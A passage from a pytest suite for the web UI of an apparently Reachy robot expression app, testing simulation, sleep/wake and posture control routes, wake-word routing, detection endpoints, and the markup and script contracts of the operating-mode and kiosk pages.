    body = r.json()
    assert "detail" in body
    assert not _intro_pool_mode_isolation.exists()


def test_intro_pool_mode_delete_reverts_to_default(
    client, _intro_pool_mode_isolation,
):
    """POST off then DELETE → file gone, GET back to default."""
    client.post("/notify/intro_pool_mode", json={"mode": "random_pool"})
    assert _intro_pool_mode_isolation.exists()

    r = client.delete("/notify/intro_pool_mode")
    body = r.json()
    assert body["ok"] is True
    assert body["cleared"] is True
    assert body["mode"] == "by_source"
    assert not _intro_pool_mode_isolation.exists()

    r2 = client.delete("/notify/intro_pool_mode")
    assert r2.json()["cleared"] is False   # idempotent


# ---- M71: WebUI simulation controls --------------------------------------


@pytest.fixture
def _sim_request_isolation(tmp_path, monkeypatch):
    """Redirect the shared guardian-request channel into tmp so /simulate/wake
    doesn't write the real /tmp control file."""
    p = tmp_path / "guardian-request.txt"
    monkeypatch.setenv("REACHY_GUARDIAN_REQUEST_FILE", str(p))
    return p


@pytest.fixture
def _sim_inject_isolation(tmp_path, monkeypatch):
    """Redirect the conv-inject inbox into tmp so /simulate/text doesn't write
    the real persistent file."""
    from reachy_subconscious_expression_app.agents import completion_handler as ch
    p = tmp_path / "conv-inject.jsonl"
    monkeypatch.setattr(ch, "CONV_INJECT_FILE", p)
    return p


def test_motors_renders_simulation_panel(client):
    """Simulation buttons live under Puppet; /motors redirects there."""
    r = client.get("/motors", follow_redirects=False)
    assert r.status_code == 307
    assert r.headers["location"] == "/glance?mode=puppet"
    r = client.get("/glance?mode=puppet")
    assert r.status_code == 200
    assert 'data-testid="simulate-wake-btn"' in r.text
    assert 'data-testid="simulate-text-btn"' in r.text
    # Signals still does not embed them
    r = client.get("/signals")
    assert 'data-testid="simulate-wake-btn"' not in r.text


def test_simulate_wake_writes_verb_with_model(client, _sim_request_isolation):
    """POST /simulate/wake writes simulate_wake:<model> to the control channel."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/simulate/wake", data={"model": "okay_nabu"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["verb"] == "simulate_wake"
    assert body["model"] == "okay_nabu"
    # the guardian poll-loop will read this exact file
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == "simulate_wake"
    assert arg == "okay_nabu"


def test_simulate_wake_empty_model_writes_argless(client, _sim_request_isolation):
    """An empty model → bare verb, guardian falls back to its default."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/simulate/wake", data={"model": ""})
    assert r.status_code == 200
    assert r.json()["model"] is None
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == "simulate_wake"
    assert arg is None


def test_simulate_text_injects_user_turn(client, _sim_inject_isolation):
    """POST /simulate/text defaults role=user and writes one JSONL line."""
    import json
    r = client.post("/simulate/text", data={"text": "what time is it?"})
    assert r.status_code == 200
    body = r.json()
    assert body["ok"] is True
    assert body["role"] == "user"
    lines = _sim_inject_isolation.read_text().splitlines()
    assert len(lines) == 1
    obj = json.loads(lines[0])
    assert obj["role"] == "user"
    assert obj["content"] == "what time is it?"


def test_simulate_text_system_role(client, _sim_inject_isolation):
    """role=system is honoured (passive note path preserved)."""
    import json
    r = client.post("/simulate/text",
                    data={"text": "ambient note", "role": "system"})
    assert r.status_code == 200
    assert r.json()["role"] == "system"
    obj = json.loads(_sim_inject_isolation.read_text().splitlines()[0])
    assert obj["role"] == "system"


def test_simulate_text_rejects_empty(client, _sim_inject_isolation):
    """Empty/whitespace text → 400, nothing written."""
    r = client.post("/simulate/text", data={"text": "   "})
    assert r.status_code == 400
    assert not _sim_inject_isolation.exists()


# ---- M8 legacy sleep/wake routes — now via the shared control channel ------
#
# /sleep and /wake predate M59. They used to hand-write a 3-line
# ``verb\nreason\nts`` payload to a HARD-CODED /tmp path, ignoring
# REACHY_GUARDIAN_REQUEST_FILE and bypassing the atomic-write helper. They now
# go through live_contracts.write_guardian_request like every other control
# verb: one env-overridable, atomic, single verb line. Reusing
# _sim_request_isolation (which redirects the env var) proves the override is
# honoured — a write to the redirected tmp file, never the real /tmp control
# file.


def test_sleep_writes_bare_verb_via_overridable_channel(client, _sim_request_isolation):
    """POST /sleep writes the bare ``sleep`` verb to the env-redirected channel
    (honouring REACHY_GUARDIAN_REQUEST_FILE — no longer the hard-coded /tmp file)
    and echoes the operator's reason back unchanged."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/sleep", data={"reason": "nap-time"})
    assert r.status_code == 200
    assert r.json() == {"ok": True, "action": "sleep", "reason": "nap-time"}
    # single-line verb payload landed in the redirected file (not /tmp)...
    assert _sim_request_isolation.read_text() == "sleep\n"
    # ...and the guardian's consumer parses it as the bare verb, no arg.
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == lc.VERB_SLEEP
    assert arg is None


def test_wake_writes_bare_verb_via_overridable_channel(client, _sim_request_isolation):
    """POST /wake mirrors /sleep — the bare ``wake`` verb through the same
    env-overridable, single-line contract, echoing the operator's reason.
    Default conversation=true (Active path); body-only uses conversation=false."""
    from reachy_subconscious_expression_app.core import live_contracts as lc
    r = client.post("/wake", data={"reason": "back-online"})
    assert r.status_code == 200
    assert r.json() == {
        "ok": True, "action": "wake", "reason": "back-online",
        "conversation": True,
    }
    assert _sim_request_isolation.read_text() == "wake\n"
    verb, arg = lc.consume_guardian_request_full(_sim_request_isolation)
    assert verb == lc.VERB_WAKE
    assert arg is None


# ---- /control/stand_up_straight — manual neutral-posture control ------------


@pytest.fixture
def _isolated_desires_queue(tmp_path, monkeypatch):
    """Redirect the desires queue the control routes construct (`DesiresQueue()`)
    to a tmp file so the test never touches the real /tmp/reachy-desires.jsonl."""
    from reachy_subconscious_expression_app.core import queue as queue_mod
    p = tmp_path / "desires.jsonl"
    real = queue_mod.DesiresQueue
    monkeypatch.setattr(queue_mod, "DesiresQueue", lambda: real(path=p))
    return p


def test_control_stand_up_straight_queues_desire(client, _isolated_desires_queue):
    """POST /control/stand_up_straight → 200 + {ok, action} and a
    ``stand_up_straight``-marker desire lands on the desires queue (the WebUI
    is a sidecar — it signals the subconscious motor owner, never drives
    motors itself)."""
    import json
    r = client.post("/control/stand_up_straight")
    assert r.status_code == 200
    assert r.json() == {"ok": True, "action": "stand_up_straight"}
    # Exactly one desire landed on the (redirected) queue...
    lines = _isolated_desires_queue.read_text().splitlines()
    assert len(lines) == 1
    obj = json.loads(lines[0])
    # ...carrying the marker primitive the motion executor special-cases.
    assert obj["primitives"] == ["stand_up_straight"]
    assert obj["source"] == "reaction"
    assert obj["intent"] == "calm"


def test_glance_tab_renders_mode_pad_only(client):
    """Glance is mode pad + state badge — no journal/detection filler."""
    r = client.get("/glance")
    assert r.status_code == 200
    t = r.text
    assert 'data-testid="glance-mode"' in t
    assert 'data-testid="glance-journal"' not in t
    assert 'data-testid="glance-detection"' not in t
    assert 'Recent activity logged' not in t
    assert 'Detection present' not in t
    # contract checked solely in test_live_slug_gates.py


def test_glance_is_home_not_a_tab(client):
    """Operating Mode is the default page; no main-nav tab bar."""
    t = client.get("/glance").text
    assert 'data-testid="operating-mode-page"' in t
    assert 'data-testid="top-nav"' not in t
    # Settings → Home still links back
    s = client.get("/settings").text
    assert 'href="/glance"' in s
    assert 'data-testid="settings-back-live"' in s


def test_glance_has_mode_switcher_buttons(client):
    """Operating Mode: compact tabs + attached details panel per mode."""
    t = _glance_logic_src(client.get("/glance").text)
    assert 'data-testid="mode-tabs"' in t
    assert 'role="tablist"' in t
    for tid in ("mode-sleep", "mode-wake", "mode-guard", "mode-puppet"):
        assert f'data-testid="{tid}"' in t
    assert "mode-tab" in t
    assert "mode-tab--active" in t
    assert "mode-tab--live" in t
    assert "desiredMode" in t
    assert "modeFromLive" in t
    assert "badgeFor" in t
    assert "mode-panel__blurb" in t
    assert "Sleep" in t
    assert "Active" in t
    assert "Puppet" in t
    assert 'data-testid="mode-specifics"' in t
    assert 'data-testid="panel-puppet"' in t
    assert "selectMode('sleep')" in t
    assert "selectMode('puppet')" in t
    # Mode tabs request lifecycle immediately (sleep / wake / enter guard)
    assert "selectMode" in t
    assert "requestTransition('/sleep'" in t
    assert "requestTransition('/wake'" in t
    assert "requestTransition('/guard/enter'" in t
    # No redundant panel lifecycle action buttons (tabs apply transitions)
    assert 'data-testid="sleep-panel-request"' not in t
    assert 'data-testid="active-panel-wake"' not in t
    assert 'data-testid="guard-enter-btn"' not in t
    assert 'data-testid="guard-exit-btn"' not in t
    assert '/static/mode-poses/sleep.jpg' in t
    assert '/static/mode-poses/puppet.jpg' in t


def test_sleep_panel_hosts_wake_word_pad(client):
    """Sleep tab surfaces arm/default + mic listen (not only routing chips)."""
    t = _glance_logic_src(client.get("/glance?mode=sleep").text)
    assert 'data-testid="panel-sleep"' in t
    assert 'data-testid="sleep-wake-pad"' in t
    assert 'data-testid="sleep-wakeup-toggle"' not in t
    assert 'data-testid="sleep-wakeup-off"' not in t
    assert 'data-testid="sleep-wakeup-on"' not in t
    assert 'data-testid="sleep-wake-list"' in t
    assert 'data-testid="sleep-wake-save"' in t
    assert 'data-testid="sleep-wake-inject"' in t
    assert 'data-testid="sleep-wake-settings-link"' in t
    # Per-word arm toggles use Listening / Not listening (not off/armed jargon)
    assert "Not listening" in t
    assert "Listening" in t
    assert "sleep-wake-arm__idle" in t
    assert "sleep-wake-arm__live" in t
    # Route legend + labels: action words (guard/help) vs chat
    assert 'data-testid="sleep-wake-route-legend"' in t
    assert "Not every word opens chat" in t
    assert "wakeRouteShort" in t
    assert "sleep-wake-route" in t
    assert "Guard toggle" in t
    assert "wakeActionWords" in t
    # Logic lives in glance_mode.js companion
    assert "loadWakePad" in t
    assert "wakeSave" in t
    assert "/wake_words/armed" in t
    assert "setWakeListening" in t
    assert "/listening" in t
    # Live-page policy: arm toggles are buttons, not form checkboxes
    from pathlib import Path
    glance_src = Path(
        "reachy_subconscious_expression_app/webui/templates/glance.html"
    ).read_text()
    assert 'type="checkbox"' not in glance_src
    assert "<select" not in glance_src
    # Per-word primary button labels are Listening / Not listening, not Off/Armed
    arm_block_start = glance_src.find("sleep-wake-arm__idle")
    arm_block_end = glance_src.find("sleep-wake-name", arm_block_start)
    assert arm_block_start > 0 and arm_block_end > arm_block_start
    arm_block = glance_src[arm_block_start:arm_block_end]
    assert "Not listening" in arm_block
    assert "Listening" in arm_block
    # Avoid old jargon as the visible primary labels on per-word toggles
    assert ">Off<" not in arm_block and ">Armed<" not in arm_block
    assert ">off<" not in arm_block and ">armed<" not in arm_block
    # Broken badge uses "cannot listen" (not arm jargon)
    assert "cannot listen" in glance_src
    assert "cannot arm" not in glance_src
    # Dirty/load race guards live in companion JS
    assert "wakeDirty" in t
    assert "_wakeLoadGen" in t
    assert "wakeDefault || armed[0]" in t
    # Refresh confirms when dirty, then force-reloads and clears wakeDirty
    assert "refreshWakePad" in t
    assert "refreshWakePad()" in glance_src
    assert "Discard unsaved listening-set" in t
    # Force path must clear dirty after successful armed apply (no lying Save ★)
    assert "if (force)" in t and "wakeDirty = false" in t
    # Mid-edit invalidates in-flight loads (toggle/default bump gen)
    assert "this._wakeLoadGen++" in t
    # Leave-Sleep dirty confirm
    assert "Unsaved listening-set" in t


def test_wake_armed_payload_includes_route_labels(client):
    """GET /wake_words/armed exposes per-word action/chat routing for Sleep pad."""
    r = client.get("/wake_words/armed")
    assert r.status_code == 200
    body = r.json()
    assert "routes" in body
    assert "action_words" in body
    assert body["action_words"].get("guard")  # e.g. alexa
    assert body["action_words"].get("help")   # e.g. okay_computer
    routes = body["routes"]
    assert isinstance(routes, dict) and routes
    # Every route entry carries kind + operator labels for the Sleep pad
    for name, meta in routes.items():
        assert isinstance(meta, dict), name
        assert "kind" in meta and meta["kind"], f"{name} missing kind"
        assert "short" in meta and meta["short"], f"{name} missing short"
        assert "label" in meta, f"{name} missing label"
    guard_id = body["action_words"]["guard"]
    help_id = body["action_words"]["help"]
    if guard_id in routes:
        assert routes[guard_id]["kind"] == "guard"
        assert "guard" in routes[guard_id]["short"].lower()
    if help_id in routes:
        assert routes[help_id]["kind"] == "help"
    # Chat-like models (persona chat) expose kind=chat when present in library
    chat_routes = {
        n: meta for n, meta in routes.items() if meta.get("kind") == "chat"
    }
    if chat_routes:
        for n, meta in chat_routes.items():
            assert meta["kind"] == "chat"
            label = meta.get("label") or ""
            assert "chat" in label.lower()
            assert meta.get("short")
    else:
        # Library with zero chat models is unusual; still require non-empty routes
        assert routes


def test_glance_opens_on_live_mode_without_query(client, monkeypatch):
    """Without ?mode=, pad opens on guardian lifecycle (sleep/active/guard)."""
    from reachy_subconscious_expression_app.webui.routers import glance as glance_mod
    monkeypatch.setattr(glance_mod, "resolve_live_mode", lambda: "sleep")
    t = _glance_logic_src(client.get("/glance").text)
    # Server-rendered pin false → client may follow WS; initial is sleep
    assert 'operatingMode(' in t
    import html as _html
    assert '"sleep"' in _html.unescape(t)


def test_glance_query_mode_pins_panel(client):
    """?mode=puppet deep-link opens the puppet overlay, not a lifecycle."""
    t = _glance_logic_src(client.get("/glance?mode=puppet").text)
    assert 'data-testid="panel-puppet"' in t
    assert "puppetToolsOpen" in t
    assert "togglePuppetTools" in t
    assert "puppet-overlay" in t
    # Overlay must not exit Guard or force a wake just to open tools.
    assert "Wake for puppet" not in t
    assert "m === 'puppet'" in t  # selectMode still accepts the alias


def test_puppet_panel_has_tts_input_and_play(client):
    """Puppet tools pad: TTS text field + Speak → /voice/preview."""
    t = _glance_logic_src(client.get("/glance?mode=puppet").text)
    assert 'data-testid="puppet-tts"' in t
    assert 'data-testid="puppet-tts-input"' in t
    assert 'data-testid="puppet-tts-play"' in t
    assert 'data-testid="puppet-tts-result"' in t
    assert "playTts" in t
    assert 'data-testid="puppet-tts-history"' in t
    assert "replayTts" in t
    assert "/voice/preview" in t
    # Live-page policy forbids <input>; contenteditable is the allowed field.
    assert "contenteditable=" in t
    assert 'contenteditable="false"' not in t
    # Speak clickable unless busy / mode switch / speakers mute-all latch
    # (not hard-disabled merely because announce gate is off — arm=1 handles that)
    assert 'speakersMutedNow()' in t
    assert ':disabled="ttsBusy || busy || isPending() || speakersMutedNow()"' in t
    assert "arm" in t and "announce" in t.lower()


def test_active_panel_has_persona_picker(client):
    """Persona / wake-word change lives on Sleep; Active keeps a contract stub."""
    t = _glance_logic_src(client.get("/glance?mode=sleep").text)
    assert 'data-testid="panel-sleep"' in t
    assert 'data-testid="sleep-persona"' in t
    assert 'data-testid="sleep-persona-current"' in t
    assert 'data-testid="persona-picker-modal"' in t
    assert "openPersonaPicker" in t
    assert "/personas/select" in t
    assert "/personas/list" in t
    # Hidden Active stub remains for older contracts
    assert 'data-testid="active-persona"' in t
    # Not a global multi-persona list in overview chrome
    assert 'data-testid="overview-armed"' not in t
    active = t[t.find('data-testid="panel-active"'): t.find('data-testid="panel-guard"')]
    assert 'data-testid="sleep-persona-current"' not in active
    assert "Hang up" in active


def test_sleep_and_wake_reject_get_accept_post(client):
    """Regression: Glance must not link GET to these control verbs."""
    assert client.get("/sleep").status_code == 405
    assert client.get("/wake").status_code == 405
    assert client.post("/sleep").status_code == 200
    assert client.post("/wake").status_code == 200



def test_active_detection_meta_and_image_endpoints(client, tmp_path, monkeypatch):
    """New endpoints for active image+vector component return data when persisted, 404/empty otherwise."""
    import os
    for fn in ("/tmp/active_last_detection.json", "/tmp/active_last_detection.jpg"):
        try: os.unlink(fn)
        except: pass
    # no data
    r = client.get("/active/last_detection")
    assert r.status_code == 200
    j = r.json()
    assert j.get("present") is False

    # persist fake via SHIPPED _persist_active_detection (drives real path, not direct write)
    import time
    from pathlib import Path
    from reachy_subconscious_expression_app.guardian.orchestrator import Guardian
    jpeg = b"\xff\xd8\xff" + b"fakejpeg" + b"\xff\xd9"
    g = object.__new__(Guardian)
    g._persist_active_detection(jpeg, 0.13, 1.97, True, True)

    rj = client.get("/active/last_detection")
    assert rj.status_code == 200
    jj = rj.json()
    assert jj["present"] is True
    assert abs(jj["yaw_delta"] - 0.13) < 0.001
    assert abs(jj["pitch_delta"] - 1.97) < 0.01
    assert jj["has_person"] and jj["has_face"]
    assert "/active/last_detection.jpg" in jj.get("image_url", "")

    ri = client.get("/active/last_detection.jpg")
    assert ri.status_code == 200
    assert ri.headers["content-type"].startswith("image/")
    assert len(ri.content) > 5

    # drive with REAL res from _active_grab_and_detect_person() (supports Tiered post-merge) then _persist_from_res + route
    from unittest.mock import MagicMock, patch
    from reachy_subconscious_expression_app.guardian.orchestrator import Guardian
    from reachy_subconscious_expression_app.guard.vision import TieredDetector, Detection
    g2 = object.__new__(Guardian)
    fake_frame = MagicMock()
    fake_frame.shape = (480, 640, 3)
    g2._reachy = MagicMock()
    g2._reachy.media.get_frame.return_value = fake_frame

    def _y(f): return [Detection("person", 0.9, (100, 190, 90, 120), "yolo")]
    fake_clf = MagicMock(); fake_clf.empty.return_value = False
    with patch("cv2.CascadeClassifier", return_value=fake_clf, create=True), patch("cv2.data.haarcascades", "/", create=True):
        tdet = TieredDetector(yolo_loader=lambda: _y)
        tdet._haar_pass = lambda fr: [Detection("face", 0.7, (105, 195, 50, 55), "haar")]
    g2._wake_person_detector = tdet
    with patch('reachy_subconscious_expression_app.guardian.orchestrator._get_guard_detector', return_value=tdet):
        real_res = g2._active_grab_and_detect_person()
    assert real_res.get("has_face"), "real grab via Tiered+merge must provide has_face for pitch vector"
    assert real_res.get("present")
    j2 = real_res.get("jpeg") or jpeg
    g2._persist_from_res(real_res, j2)
    rj2 = client.get("/active/last_detection")
    jj2 = rj2.json()
    assert jj2["has_person"] and jj2["has_face"]
    # pitch delta present for labelled vector
    assert "pitch_delta" in jj2
    # image_url when jpeg was provided to persist
    if j2:
        j = str(jj2)
        assert "image_url" in j

    # also: when no jpeg (encode fail case), metadata still serves present+has_face so vectors show (x-show on present now)
    for fn in ("/tmp/active_last_detection.json", "/tmp/active_last_detection.jpg"):
        try: os.unlink(fn)
        except: pass
    g3 = object.__new__(Guardian)
    g3._persist_from_res({"present": True, "center_offset": 0.05, "vertical_offset": -0.1, "has_person": True, "has_face": True}, None)
    rj3 = client.get("/active/last_detection")
    jj3 = rj3.json()
    assert jj3.get("present") is True
    assert jj3["has_face"]
    assert "pitch_delta" in jj3
    # no image_url, but data for vectors is there
    s = str(jj3)
    assert "image_url" not in s
    u = jj3.get("image_url")
    assert not u


def test_glance_has_no_detection_filler_panel(client):
    """Detection endpoints remain; Glance UI no longer shows the filler block."""
    t = client.get("/glance").text
    assert 'data-testid="glance-detection"' not in t
    assert 'Detection present' not in t
    assert 'See full in Signals' not in t


def test_fire_queues_when_motors_engaged():
    """Fire enqueues during Guard/Active/Sleep; only e-stop refuses."""
    from pathlib import Path
    js = Path("reachy_subconscious_expression_app/webui/static/glance_mode.js").read_text(
        encoding="utf-8"
    )
    i = js.find("fireBlockReason")
    assert i > 0
    block = js[i:i + 700]
    assert "Exit Guard first" not in block
    assert "motors at rest in Sleep" not in block
    assert "E-stop" in block
    play = js[js.find("async play(mode)"): js.find("async resetHead")]
    assert "Exit Guard first" not in play
    assert "ensureAwakeForMotion" in play
    assert "syncFireFromWs" in js
    assert "playing:" in play or "firing:" in play
    assert "Guard holds motors" in play
    html = Path(
        "reachy_subconscious_expression_app/webui/templates/glance.html"
    ).read_text(encoding="utf-8")
    fire = html[html.find("express-fire-btn"): html.find("express-preview-btn")]
    assert "guardEngaged" not in fire
    assert "liveMode==='guard'" not in fire
    assert "puppet-overlay" in html
    assert "togglePuppetTools" in js
    assert "selectMode('puppet')" in html
    assert "overlay_drag.js" in html
    assert 'data-overlay-drag="r3d-hud"' not in html
    assert 'data-overlay-drag="puppet"' not in html
    assert "puppet-slideout" in html
    assert 'data-slideout-edge="left"' in html
    assert 'data-overlay-drag="wakeup"' not in html
    assert 'data-overlay-drag="modes"' in html
    assert 'data-testid="mode-card"' in html
    assert 'data-testid="mode-glance"' in html
    assert 'data-testid="mode-watch"' in html
    assert 'data-testid="lifecycle-pad"' in html
    assert ">tools</span>" not in html
    assert 'data-testid="pane-toggle-puppet"' in html
    assert 'data-testid="pane-toggle-modes"' in html
    assert 'data-testid="pane-toggle-sensors"' in html
    assert 'data-pane-toggle="puppet"' in html
    assert 'data-pane-toggle="modes"' in html
    assert 'data-pane-toggle="sensors"' in html
    assert 'data-testid="r3d-popout"' not in html
    assert 'data-testid="r3d-dock"' not in html
    assert 'data-testid="r3d-hud-dock"' not in html
    assert 'data-testid="dock-wake-toggle"' not in html
    assert 'data-testid="dock-announce-toggle"' in html
    assert 'data-testid="dock-volume-slider"' in html
    assert "setWakeListening" in Path("reachy_subconscious_expression_app/webui/static/glance_mode.js").read_text(encoding="utf-8") or "setWakeListening" in html
    assert "hud().toggleAnnounce()" in html
    assert "hud().setVolume" in html
    modes_block = html[html.find('data-testid="mode-card"'): html.find('data-testid="mode-tabs"') + 80]
    assert "data-overlay-resize" not in modes_block
    assert 'data-testid="wakeup-drag-handle"' not in html
    assert 'data-testid="modes-drag-handle"' in html
    r3d = Path(
        "reachy_subconscious_expression_app/webui/static/robot_3d.js"
    ).read_text(encoding="utf-8")
    assert "enableRotate = false" in r3d
    drag = Path(
        "reachy_subconscious_expression_app/webui/static/overlay_drag.js"
    ).read_text(encoding="utf-8")
    assert "reachyMakeDraggable" in drag
    assert "HUD_FREE" in drag
    assert "r3d-hud--pop" in drag
    assert "overlay-resize" in drag
    assert "applyBox" in drag
    assert "wakeup:" not in drag
    assert "puppet:" not in drag
    assert "modes:" in drag
    assert "function isKiosk()" in drag
    assert "if (isKiosk()) return;" in drag
    assert "syncCompactOverlay" in js
    assert "ov.set('modes', true, { auto: true })" in js
    assert "ov.set('guard', true, { auto: true })" in js
    assert "puppetOpen" in js


def test_select_mode_reverts_panel_on_control_failure():
    """Optimistic applyMode must be undone if /sleep|/wake|/guard fails."""
    from pathlib import Path
    js = Path("reachy_subconscious_expression_app/webui/static/glance_mode.js").read_text(
        encoding="utf-8"
    )
    i = js.find("async selectMode")
    assert i > 0
    block = js[i:i + 2200]
    assert "revertPanel" in block
    assert "prevMode" in block
    assert "prevPinned" in block


def test_wake_words_thresholds_not_editable_lie():
    """Settings must not claim threshold save until armed_set stores them."""
    from pathlib import Path
    html = Path(
        "reachy_subconscious_expression_app/webui/templates/wake_words.html"
    ).read_text(encoding="utf-8")
    assert "not stored yet" in html.lower()
    assert "thresholds: this.thresholds" not in html
    assert ":disabled=\"!$root.armed" not in html
    assert "isArmed(" in html
    assert "changeLibrary" in html
    assert "beforeunload" in Path(
        "reachy_subconscious_expression_app/webui/static/glance_mode.js"
    ).read_text(encoding="utf-8")

def test_ui_density_spectrum_control(client):
    """Simple/Full chip is in the HUD; wake table stays in the DOM."""
    from pathlib import Path
    t = client.get("/glance").text
    assert 'data-testid="ui-density"' in t
    assert 'data-testid="ui-density-simple"' in t
    assert 'data-testid="ui-density-operate"' in t
    assert 'data-testid="ui-density-setup"' in t
    assert "reachy-ui-density" in t
    assert "setUiDensity" in t
    assert 'data-ui-density="simple"' in t
    # Wake-word table remains in markup (Simple hides via CSS, not details)
    assert 'data-testid="sleep-wake-list"' in t
    assert 'data-testid="sleep-wake-pad"' in t
    # Navbar wake toggle is gone — no replacement control
    assert 'data-testid="sleep-wakeup-toggle"' not in t
    css = Path(
        "reachy_subconscious_expression_app/webui/static/style.css"
    ).read_text(encoding="utf-8")
    assert 'data-testid="sleep-wake-pad"' in t
    assert 'data-testid="sleep-wakeup-toggle"' not in t
    assert "<details" in t  # service routes still use details; table is not inside one
    # E-stop / 3D / killMotors contracts untouched
    assert 'data-testid="topbar-terminate-motors"' in t
    assert 'data-testid="topbar-hangup"' in t
    hang = t.split('data-testid="topbar-hangup"', 1)[1][:240]
    assert 'x-show="chatLive()"' in hang
    assert "killMotors" in t
    puppet = client.get("/glance?mode=puppet").text
    assert 'id="reachy-3d"' in puppet
    settings = client.get("/settings").text
    assert 'data-testid="ui-density"' in settings
    assert 'data-testid="settings-subnav"' in settings


def test_glance_3d_stage_variants():
    """Simple defaults to kiosk without ?stage=; faceplate/cockpit stay overrides."""
    from pathlib import Path
    base = Path(
        "reachy_subconscious_expression_app/webui/templates/base.html"
    ).read_text(encoding="utf-8")
    glance = Path(
        "reachy_subconscious_expression_app/webui/templates/glance.html"
    ).read_text(encoding="utf-8")
    css = Path(
        "reachy_subconscious_expression_app/webui/static/style.css"
    ).read_text(encoding="utf-8")
    assert 'get("stage")' in base
    assert ":data-stage=" in base
    # Absent ?stage= + Simple density -> kiosk on glance only (FOUC + Alpine)
    assert "reachyIsGlancePath" in base
    assert 'if (d === "simple" && window.reachyIsGlancePath()) v = "kiosk"' in base
    assert "return 'kiosk'" in base
    assert "level === 'simple' && onGlance ? 'kiosk' : ''" in base
    # Operate/Setup must not inherit kiosk when the query is absent
    assert "if (d === 'operate' || d === 'setup') return ''" in base
    assert 'data-testid="glance-stage"' in glance
    assert glance.count('<canvas id="reachy-3d"') == 1
    assert "robot_3d.js" in glance
    for name in ("faceplate", "cockpit", "kiosk"):
        assert f'data-stage="{name}"' in css
    assert 'data-testid="topbar-terminate-motors"' in base
    assert "killMotors" in base
    assert 'data-testid="sleep-wakeup-toggle"' not in base
    assert 'data-testid="sleep-wakeup-toggle"' not in base



def test_simple_kiosk_refined(client):
    """Kiosk Simple: four in-flow panes, hidable sides, bottom audio dock."""
    from pathlib import Path
    base = Path(
        "reachy_subconscious_expression_app/webui/templates/base.html"
    ).read_text(encoding="utf-8")
    glance = Path(
        "reachy_subconscious_expression_app/webui/templates/glance.html"
    ).read_text(encoding="utf-8")
    css = Path(
        "reachy_subconscious_expression_app/webui/static/style.css"
    ).read_text(encoding="utf-8")
    r3d = Path(
        "reachy_subconscious_expression_app/webui/static/robot_3d.js"
    ).read_text(encoding="utf-8")
    gm = Path(
        "reachy_subconscious_expression_app/webui/static/glance_mode.js"
    ).read_text(encoding="utf-8")
    assert "hud()" in gm
    assert "window.reachyHud" in gm

    assert "reachyIsGlancePath" in base
    assert 'if (d === "simple" && window.reachyIsGlancePath()) v = "kiosk"' in base
    assert "return 'kiosk'" in base

    assert 'data-testid="glance-stage-poster"' in glance
    assert 'id="reachy-stage-poster"' in glance
    assert 'data-testid="swap-main-view"' in glance
    assert 'data-testid="glance-camera"' in glance
    assert 'data-view-slot="main"' in glance
    assert 'data-view-slot="side"' in glance
    assert 'data-testid="sensor-strip"' in glance
    assert 'data-testid="sensor-dock"' in glance
    assert 'data-testid="dock-wake-toggle"' not in glance
    assert 'data-testid="dock-announce-toggle"' in glance
    assert 'data-testid="dock-volume-slider"' in glance
    assert 'data-testid="dock-sfx-toggle"' not in glance
    assert 'data-testid="dock-sfx-menu"' not in glance
    assert 'data-testid="toggle-sfx"' in glance
    assert 'data-testid="sensor-spec"' in glance
    assert 'data-testid="sensor-vol"' in glance
    assert 'data-testid="sleep-wakeup-toggle"' not in glance
    assert "sensor_strip.js" in glance
    strip = Path(
        "reachy_subconscious_expression_app/webui/static/sensor_strip.js"
    ).read_text(encoding="utf-8")
    assert "wake_armed" in strip
    assert 'label: "silent"' in strip
    assert 'label: "loud"' in strip
    assert "CLASS_RGB" in strip
    assert "--kiosk-sensors" in css
    assert 'html[data-ui-density="simple"][data-stage="kiosk"] .sensor-strip' in css
    assert "sensor-strip__dock" in css
    assert "minmax(196px, 252px)" in css
    assert glance.count('<canvas id="reachy-3d"') == 1
    assert 'data-testid="r3d-preview-badge"' in glance
    assert "mode-card__avatar" in glance
    assert "previewing" in gm
    assert "camera.position.set(0.68, 0.44, 0.86)" in r3d
    assert "armPosterFallback" in r3d
    assert "POSTER_FALLBACK_MS" in r3d
    assert "/guard/latest_capture" in r3d
    assert "/camera/latest" in r3d
    assert "/camera/capture" in r3d
    assert "topbar-thumb-img" in r3d
    assert "shouldBoot3d" in r3d
    assert "kioskHero" in r3d
    assert "kioskHud" in r3d
    assert "syncKioskHud" in r3d
    assert "r3d-panel--hud" in r3d
    boot_fn = r3d[r3d.find("function shouldBoot3d"): r3d.find("function r3dPanel")]
    assert "return true" in boot_fn
    assert "return false" not in boot_fn
    assert "--r3d-hud-size" in css
    hud_css = css.find(
        'html[data-ui-density="simple"][data-stage="kiosk"] .mode-shell--stage:not([data-mode="puppet"]) #reachy-3d'
    )
    assert hud_css > 0
    assert "r3d-hud--in-puppet" in css[hud_css: hud_css + 700]
    assert ".puppet-layout__viz #reachy-3d" in css
    assert ".mode-card__avatar #reachy-3d" in css
    assert ".r3d-preview-badge" in css
    assert ".r3d-panel--poster:not(.r3d-panel--hud) canvas#reachy-3d" in css

    chat = gm[gm.find("chatLive()"): gm.find("lifecycleConfirmed()")]
    assert "c.session_id" in chat
    assert "c.alive" not in chat
    assert "session_id" in chat
    assert "s === 'listening'" not in chat
    assert 'data-testid="simple-primary-active"' in glance
    prim = glance.split("simple-primary-active", 1)[1][:500]
    assert 'x-show="chatLive()"' in prim

    assert 'data-testid="ui-density"' in base
    assert 'html[data-ui-density="simple"] .ui-density' in css
    btn = css.find('html[data-ui-density="simple"] .ui-density__btn')
    assert btn > 0
    assert "text-transform: uppercase" in css[btn: btn + 500]
    assert 'header.hud-bar:hover [data-testid="topbar-settings"]' not in css
    assert ".hud-island--sound" in css
    assert "topbar-r3d-hud" not in css
    assert 'data-testid="topbar-r3d-hud"' not in base
    assert 'data-testid="topbar-camera-stream"' in base
    assert "toggleCameraStream" in base
    assert "loadCameraStream" in base
    assert "/camera/stream" in base
    assert "data-camera-stream" in base
    assert "reachy-camera-stream" in base
    assert "reachyApplyCameraStream" in base
    assert "cameraStreamOn" in r3d
    assert "applyCameraStream" in r3d
    assert "removeAttribute('src')" in r3d
    assert "window.reachyApplyCameraStream" in r3d
